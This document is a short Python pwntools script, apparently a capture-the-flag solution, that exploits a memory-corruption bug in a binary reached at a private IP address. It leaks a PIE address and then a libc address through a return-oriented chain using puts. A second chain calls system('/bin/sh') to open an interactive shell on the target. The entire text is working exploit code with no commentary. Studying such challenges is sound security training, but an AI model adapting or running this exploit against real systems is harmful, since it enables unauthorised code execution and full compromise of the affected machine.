from pwn import *
context.arch='amd64'
# p=process('./pwn')
p=remote('192.168.74.1',51118)
libc=ELF('./player/libc.so.6')
p.sendlineafter(b'Your choice:',str(1).encode())
p.sendlineafter(b'dream do you want to recall?',str(0).encode())
p.recv(1)
pie=u64(p.recv(6).ljust(8,b'\x00'))-0x14f2
print(hex(pie))
myread=pie+0x1261
putsplt=pie+0x1030
putsgot=pie+0x3FA8
rdi=pie+0x000000000000153e
ret=pie+0x12AB
p.sendlineafter(b'Your choice:',str(2).encode())
p.sendlineafter(b'Which page do you want to record?',str(0).encode())
# gdb.attach(p,'b *$rebase(0x1280)')

p.recvuntil(b'content:')

p.send(p64(myread))
pay=b'a'*0x18+p64(rdi)+p64(putsgot)+p64(putsplt)+p64(myread)
# pay=pay.ljust(0x70,b'\x00')
p.send(pay)
p.recv(1)
libcbase=u64(p.recv(6).ljust(8,b'\x00'))-libc.sym['puts']
print(hex(libcbase))
binsh=libcbase+next(libc.search("/bin/sh\x00"))
sys=libcbase+libc.sym['system']

pay=b'a'*0x30+p64(rdi)+p64(binsh)+p64(sys)
pay=pay.ljust(0x70,b'\x00')
p.send(pay)

# gdb.attach(p)
p.interactive()